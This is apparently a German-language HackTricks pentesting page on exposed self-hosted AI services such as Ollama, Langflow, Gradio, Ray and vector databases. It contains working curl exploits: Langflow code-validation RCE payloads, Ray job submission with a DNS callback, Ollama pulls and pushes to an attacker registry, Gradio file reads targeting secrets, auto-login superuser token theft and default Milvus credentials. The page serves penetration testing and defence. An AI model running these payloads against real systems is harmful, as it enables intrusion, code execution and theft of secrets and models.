# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Offengelegte selbst gehostete KI-Dienste

{{#include ../banners/hacktricks-training.md}}

Teams, die KI-Funktionen entwickeln, betreiben häufig eigene Modell-Runner, Agenten-Builder, Demo-UIs, Rechencluster und Vektordatenbanken. Viele dieser Tools wurden für einen Laptop oder ein geschlossenes Labornetzwerk entwickelt und haben daher **standardmäßig keine Authentifizierung** oder werden mit einer aktivierten Authentifizierungsumgehung ausgeliefert. Wenn ein solcher Dienst für einen Angreifer erreichbar ist, fallen die Auswirkungen in der Regel in eine dieser Kategorien:

- Kostenlose Nutzung von GPUs und Modellen sowie Diebstahl privater Modelle.
- Offenlegung von Prompts, Dokumenten und Embeddings.
- Offenlegung von Geheimnissen aus der Prozessumgebung (LLM-Anbieterschlüssel, Cloud-Zugangsdaten).
- Codeausführung, da einige dieser APIs Code **als Funktion** ausführen.

Auf dieser Seite wird beschrieben, wie Sie diese Dienste finden und was Sie bei den einzelnen API-Typen testen sollten. Informationen zum Absichern eines selbst gehosteten Inferenzservers und zur `/slots`-Datenpanne in llama.cpp finden Sie unter [Absicherung selbst gehosteter LLM-Inferenz](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints). Informationen zu bösartigen Modelldateien finden Sie unter [RCE über KI-Modelle](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Fingerabdruckerkennung

Senden Sie diese Anfragen ohne Zugangsdaten. Eine JSON-Antwort mit den erwarteten Feldern identifiziert das Produkt und häufig auch die Version. Daran lässt sich erkennen, welche der folgenden Prüfungen zutreffen. Die Ports entsprechen den dokumentierten Standardwerten oder den in den offiziellen Ausführungsbeispielen verwendeten Ports für die Ausführung.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Produkt | Üblicher Port | Nicht authentifizierte Anfrage | Woran man es erkennt |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON mit Versionsangabe, Liste lokaler Modelle |
| Langflow | 7860 | `GET /api/v1/version` | JSON mit Langflow-Version |
| Gradio | 7860 | `GET /config` | App-Konfiguration mit Gradio-Version und Komponenten-IDs |
| Ray-Dashboard | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, Liste der eingereichten Jobs |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Heartbeat-Wert, Chroma-Version |
| Qdrant | 6333 | `GET /`, `GET /collections` | Qdrant-Version, Sammlungsliste |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Weaviate-Version, Klassen |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Sammlungsliste oder ein Authentifizierungsfehler |

Diese Dienste werden häufig auch hinter einem Reverse-Proxy unter einem Pfadpräfix veröffentlicht (zum Beispiel `/ollama/` oder `/ray/`); wiederholen Sie daher die Anfragen unter allen Präfixen, die Sie in JavaScript-Bundles oder der API-Dokumentation finden.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>Nicht authentifizierte Inferenz- und Modellverwaltungs-APIs

Modell-Runtimes stellen üblicherweise eine einzelne REST-API bereit, die Inferenz-Endpunkte mit Verwaltungs-Endpunkten kombiniert. Ollama ist ein gutes Beispiel. Es verfügt über keine integrierte Authentifizierung und bindet standardmäßig an `127.0.0.1:11434`, während `OLLAMA_HOST` die Bindeadresse ändert.<sup>[[1]](#references)[[15]](#references)</sup> Das offizielle Docker-Image setzt im Container `OLLAMA_HOST=0.0.0.0:11434`, deklariert `EXPOSE 11434` und enthält keine `USER`-Anweisung, sodass der Server im Container als Root ausgeführt wird.<sup>[[16]](#references)</sup> `EXPOSE` veröffentlicht den Port nicht auf dem Host; ob der Host erreichbar ist, hängt daher von der Bereitstellung ab. Die dokumentierten `docker run`-Befehle verwenden `-p 11434:11434`, und Docker veröffentlicht eine solche Portzuordnung auf allen Host-Schnittstellen, sofern keine Host-IP angegeben wird.<sup>[[17]](#references)[[18]](#references)</sup>

Was ein Angreifer über die jeweiligen Endpunktgruppen erreichen kann:<sup>[[2]](#references)</sup>

| Endpunkte | Auswirkungen ohne Authentifizierung |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Liste lokaler und geladener Modelle, einschließlich privater benutzerdefinierter Modelle |
| `POST /api/show` | Modelldetails, einschließlich Modelfile, Vorlage und **System-Prompt** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Kostenlose Inferenz auf der Hardware des Opfers |
| `POST /api/pull`, `/api/push` | Den Server Modelle aus einem vom Angreifer ausgewählten Registry herunterladen oder dorthin hochladen lassen |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Modelle erstellen, überschreiben oder löschen |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Eine ohne Zugangsdaten zurückgegebene Modellliste belegt bereits die Offenlegung. Benutzerdefinierte Modelle enthalten oft einen internen System-Prompt in `/api/show`. Ein Pull von Ihrem Host beweist, dass der Server Manifeste aus vom Angreifer ausgewählten Registries abruft. Ein `/api/push` zu Ihrer Registry macht aus der Offenlegung einen Modelldiebstahl. Rufen Sie bei echten Zielen keine Erstellungs- oder Löschrouten auf.

Registry-Pulls bieten auch eine Angriffsfläche für Parser, da der Server Blobs anhand von Werten aus dem Remote-Manifest speichert. Bei Probllama (CVE-2024-37032, behoben in Ollama 0.1.34) wurde der Manifest-`digest` ohne Validierung als Dateiname verwendet. Eine bösartige Registry konnte daher mit `../`-Sequenzen Dateien außerhalb des Blobs-Verzeichnisses schreiben. Durch das Pushen eines präparierten Manifests, dessen Digest auf eine lokale Datei verwies, wurde diese Datei an die Registry des Angreifers weitergegeben. Wiz erzielte RCE in Docker, wo der Server als Root läuft, indem eine gemeinsam genutzte Bibliothek geschrieben und zu `/etc/ld.so.preload` hinzugefügt wurde, und anschließend `/api/chat` aufgerufen wurde, sodass ein neuer Prozess die Bibliothek lud.<sup>[[15]](#references)</sup> Wenn ein Runner Pulls aus beliebigen Registries durchführen kann, prüfen Sie, wie er Manifestfelder in Pfade umwandelt.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>APIs, die bestimmungsgemäß Code ausführen

Verwandtes Thema: [Flowise: Überschreiben von Workflow-Code pro Anfrage](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>Job-Übermittlungs-APIs

Verteilte Compute-Frameworks betrachten die Codeausführung als ihre Hauptfunktion. Die Ray-Jobs-API am Dashboard-Port (8265) akzeptiert einen `entrypoint`-Shell-Befehl und führt ihn im Cluster aus.<sup>[[19]](#references)</sup> Die Oligo-ShadowRay-Forschung berichtet, dass die Jobs-API keine Autorisierung hat und das Dashboard an `0.0.0.0` gebunden ist. Die zugehörige CVE-2023-48022 ist umstritten, da Ray nur innerhalb eines kontrollierten Netzwerks ausgeführt werden soll.<sup>[[20]](#references)</sup> Ray fügte in Version 2.52.0 eine optionale Token-Authentifizierung hinzu (`RAY_AUTH_MODE=token`). Ray 2.59 aktiviert sie standardmäßig für lokale Cluster, die mit `ray.init()` gestartet werden; `ray start --head` kann ohne verfügbares Token weiterhin ohne Authentifizierung starten. Ray dokumentiert für Version 2.61 eine umfassendere Einführung der standardmäßigen Authentifizierung. Prüfen Sie daher die bereitgestellte Version und den Startmodus, statt davon auszugehen, dass das Dashboard offen ist.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Dashboards dieser Art haben auch Hilfsrouten, die es sich lohnt, bei älteren Versionen zu untersuchen. Vor Ray 2.8.1 rief `/log_proxy?url=` beliebige HTTP(S)-URLs ab (SSRF auf Cloud-Metadaten), und `/api/v0/logs/file` akzeptierte einen beliebigen `filename`-Pfad – beides ohne Authentifizierung.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Code-„Validierungs“-Endpunkte, die Funktionsdefinitionen ausführen

Agenten-Builder, die benutzerdefinierte Python-Komponenten akzeptieren, „validieren“ den Code manchmal, indem sie ihn mit `ast` parsen und nur die Funktionsdefinitionen mit `exec()` ausführen. Das ist nicht sicher. Python wertet **Dekoratoren und Standardwerte für Argumente bei der Definition der Funktion aus**. Daher wird dort platzierter Code ausgeführt, selbst wenn der Funktionsrumpf nie ausgeführt wird. Langflows `POST /api/v1/validate/code` funktionierte auf diese Weise und war vor Version 1.3.0 nicht authentifiziert (CVE-2025-3248). Wird eine Ausnahme ausgelöst, die die Befehlsausgabe enthält, gibt der Endpunkt die Ausgabe in der Antwort zurück:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Testen Sie jeden Endpunkt, der Benutzercode kompiliert, lintet oder „überprüft“, auf dieses Muster und bevorzugen Sie einen DNS-Callback als Nachweis.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Verschlüsselte Langflow-Variablen wiederherstellen

Nachdem Codeausführung im Langflow-Prozess erlangt wurde, suchen Sie nach dessen Datenbank und dem Instanzgeheimnis in `LANGFLOW_SECRET_KEY` oder der generierten Datei `secret_key`.<sup>[[34]](#references)[[37]](#references)</sup> Die Datei wurde in einem gemeldeten Container unter `/app/data/.cache/langflow/secret_key` gefunden, aber beide Pfade hängen von der Bereitstellung ab.<sup>[[34]](#references)</sup> Langflow verschlüsselt Zeilen vom Typ `Credential` in seiner Tabelle `variable` mit Fernet.<sup>[[34]](#references)[[36]](#references)</sup> Fragen Sie diese Zeilen ab und verwenden Sie `user_id`, um den Besitzer jedes gespeicherten Geheimnisses zu ermitteln.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Verwenden Sie den Entschlüsselungshelfer der installierten Langflow-Version, statt das Instanzgeheimnis direkt an Fernet zu übergeben.<sup>[[34]](#references)[[35]](#references)</sup> Bis einschließlich Version 1.10.0 wurde für kurze Geheimnisse (weniger als 32 Zeichen) mithilfe von gesetztem Python-`random` ein Fernet-Schlüssel erzeugt. Ab Version 1.10.1 wird der Schlüssel bei neuen Verschlüsselungen mit SHA-256 abgeleitet, während `get_fernet_for_decryption()` ältere Chiffrate weiterhin mit einem Fallback auf den Legacy-Schlüssel lesen kann.<sup>[[34]](#references)[[35]](#references)</sup> Für längere Geheimnisse wird ein separater Base64-Auffüllungszweig verwendet, sodass die korrekte Ableitung sowohl von der Schlüssellänge als auch von der Version abhängt.<sup>[[34]](#references)[[35]](#references)</sup> Informationen zum weiterführenden Zugriff aus demselben Container finden Sie unter [Runtime-Socket-Exposition](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) und [Cloud-Instanzmetadaten](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Auto-Login- und Standard-Superuser-Token-Routen

Tools für Einzelbenutzer werden oft mit einer Abkürzung ausgeliefert, die jeden Besucher als Administrator anmeldet. Ist in Langflow `AUTO_LOGIN` aktiviert, gibt `GET /api/v1/auto_login` jedem Aufrufer Tokens für den Standard-Superuser zurück. Ist die Funktion deaktiviert, antwortet die Route mit `Auto login is disabled.`.<sup>[[23]](#references)</sup> In Langflow OSS 1.0.0 bis 1.10.0 war sie standardmäßig aktiviert (CVE-2026-9103). Durch die Verkettung mit der oben genannten authentifizierungspflichtigen Codevalidierungsroute wird unauthentifizierte RCE wieder möglich (CVE-2026-9198, gemeldet von Harish Kolla).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Aktuelle offizielle Release-Pakete und Docker-Images deaktivieren die automatische Anmeldung und verlangen ein Superuser-Passwort, in Entwicklungszweigen bleibt sie jedoch aktiviert.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Auch ohne Codeausführung gewährt ein Superuser-Token Zugriff auf alle Flows und die gespeicherten Anmeldedaten der Anbieter. Einen verwandten Vorabtest für automatisierte Tests finden Sie unter [Web Black-Box AI Pentester Bots](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Datei- und RPC-Routen in ML-Demo-UIs

ML-Demo-Frameworks stellen hochgeladene und generierte Dateien über eine generische Route bereit und ermöglichen es dem Frontend, serverseitige Komponentenhilfsfunktionen aufzurufen. Gradio bietet dafür `/config`, `/upload` und `/file=<path>`. <sup>[[5]](#references)</sup>Bei ähnlichen Frameworks sollten zwei Muster geprüft werden:

- **Traversal aus einem Upload-Unterverzeichnis:** Prüft die Dateiroute lediglich, ob der Pfad innerhalb des temporären Ordners beginnt, laden Sie eine Datei hoch, um ein Unterverzeichnis anzulegen, und navigieren Sie dann mit `../` oder `%2e%2e%2f` aus diesem Verzeichnis heraus. Gradio 4.0 bis 4.10 war auf diese Weise verwundbar (CVE-2023-51449).<sup>[[26]](#references)[[27]](#references)</sup> Senden Sie die Anfrage mit `curl --path-as-is`, damit der Client den Pfad nicht normalisiert.
- **Beliebiger Methodenaufruf:** Ein Endpunkt, der mit Benutzereingaben `getattr(component, fn_name)` aufruft, ermöglicht es Angreifern, interne Hilfsfunktionen aufzurufen. Vor Version 4.13.0 war das bei Gradio mit `/component_server` möglich. In Version 4.3 bis 4.12 kopierte `move_resource_to_block_cache` beliebige lokale Dateien in den Cache, wo sie über `/file=` heruntergeladen werden konnten. In Version 3.47 bis 3.50.2 ermöglichten andere Hilfsfunktionen das Lesen von Dateien und einen SSRF-Angriff mit vollständigem Lesezugriff.<sup>[[26]](#references)[[28]](#references)</sup> Ein korrigierter Server antwortet bei Hilfsfunktionen, die nicht als Serverfunktionen gekennzeichnet sind, mit `Function not found.`<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Bei Hugging Face Spaces sind die Secrets des Space Umgebungsvariablen, daher ist `/proc/self/environ` die wertvollste Datei. Horizon3 las sie mithilfe eines HTTP-Headers `Range` aus.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Von RAG verwendete Vektordatenbanken

RAG speichert Ausschnitte der Originaldokumente, ihre Embeddings und Metadaten in einer Vektordatenbank; der Assistent fügt die besten Treffer in seinen Prompt ein. Lesezugriff legt daher den **Klartext privater Dokumente** offen. Schreibzugriff ermöglicht es Angreifern, Ausschnitte einzufügen, die später in die Prompts anderer Nutzer aufgenommen werden. Das ist eine persistente indirekte Prompt-Injection (siehe [KI-Prompts](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Prüfen Sie bei selbst gehosteten Vektordatenbanken, ob eine Authentifizierung eingerichtet oder der anonyme Zugriff aktiviert ist:

- **Qdrant**: Selbst bereitgestellte Instanzen lauschen auf allen Schnittstellen und verfügen über keine Authentifizierung. Ist ein Schlüssel konfiguriert, wird er im Header `api-key` oder als `Authorization: Bearer` übermittelt. Es kann schreibgeschützte Schlüssel und Schlüssel geben, die auf einzelne Collections beschränkt sind.<sup>[[11]](#references)</sup>
- **Chroma**: Die Authentifizierung ist standardmäßig deaktiviert. Die Token-Authentifizierung verwendet `Authorization` oder `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: Wenn anonymer Zugriff aktiviert ist, werden Anfragen ohne Zugangsdaten als `user: anonymous` authentifiziert und erhalten die Berechtigungen dieses Nutzers.<sup>[[30]](#references)</sup>
- **Milvus**: Die Authentifizierung ist deaktiviert, sofern `common.security.authorizationEnabled` nicht auf `true` gesetzt ist. Ist sie aktiviert, lautet das Passwort des Standardbenutzers `root` `Milvus`, und das Tokenformat ist `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Eine Antwort mit privaten Daten ohne Zugangsdaten weist auf eine Offenlegung hin. Wenn die Authentifizierung aktiviert ist, überprüfen Sie unveränderte Standardkonten gesondert:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Prüfen Sie, ob die Nutzdaten Dokumenttexte, Benutzerkennungen oder Mandantennamen enthalten. Um Schreibzugriff nachzuweisen, ohne Produktionsdaten zu manipulieren, erstellen und löschen Sie umgehend eine leere, eindeutig benannte Sammlung – und nur, wenn der Prüfungsumfang dies zulässt.

Auch bei diesen Servern kann die Authentifizierung zu spät greifen. Im Python-FastAPI-Server von Chroma (1.0.0 bis mindestens 1.5.8, CVE-2026-45829) erstellte die Route zum Anlegen einer Sammlung die vom Client bereitgestellte Einbettungsfunktion vor der Authentifizierungsprüfung. Eine Konfiguration, die auf ein von einem Angreifer kontrolliertes Hugging-Face-Modell mit `trust_remote_code: true` verwies, führte den Code des Angreifers aus, selbst wenn die Anfrage abgelehnt wurde. Das Rust-Frontend war nicht betroffen.<sup>[[32]](#references)</sup> Wenn eine Anfrage Modell- oder Plug-in-Konfigurationen enthält, testen Sie sie ohne Zugangsdaten und achten Sie auf einen ausgehenden Abruf aus Ihrem Modell-Repository.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Ollama-FAQ](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Ollama-API-Dokumentation](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Langflow-README](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Langflow-Quellcode – API-v1-Endpunkte](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Gradio-Quellcode – routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Gradio-Quellcode – http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Ray-Quellcode – job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox – Ray, Versionen 2.6.3 und 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Chroma-Quellcode – Standardwerte des Python-Clients](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Chroma-Quellcode – FastAPI-Serverrouten](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant – Sicherheit](https://qdrant.tech/documentation/security/)
- [12] [Qdrant-OpenAPI-Spezifikation](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Weaviate-OpenAPI-Spezifikation](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus – Mit dem Milvus-Server verbinden](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz – Probllama: Schwachstelle zur Remotecodeausführung in Ollama (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Ollama-Dockerfile](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Ollama-Docker-Dokumentation](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [Ray-Jobs-REST-API](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo – ShadowRay: Erste bekannte Angriffskampagne, die KI-Workloads ins Visier nahm und in freier Wildbahn ausgenutzt wurde](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Ray-Token-Authentifizierung](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai – Unsicher bei jeder Geschwindigkeit: Missbrauch von Python Exec für nicht authentifizierte RCE in Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Langflow-Quellcode – Login-Router](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD – CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD – CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai – Ausnutzung von Schwachstellen beim Lesen von Dateien in Gradio zum Diebstahl von Geheimnissen aus Hugging Face Spaces](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Gradio-Sicherheitshinweis GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Gradio-Fix-Commit für `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook – Chroma-native Authentifizierung](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate – Authentifizierung](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus – Benutzerzugriff authentifizieren](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer – ChromaToast wird vor der Authentifizierung bereitgestellt](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [IBM-Sicherheitsbulletin – Nicht authentifizierte Remotecodeausführung durch Umgehung der automatischen Anmeldung und Codevalidierung (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Langflow-Hinweis – schwache Fernet-Schlüsselableitung und Wiederherstellung von Zugangsdaten](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Quelle zur Ableitung des Langflow-Authentifizierungsschlüssels und zur Entschlüsselung](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Langflow-Quelle für die Variablenspeicherung](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck – Derselbe Angreifer, eine andere Tür](https://www.vulncheck.com/blog/microsoft-secret-hunter)
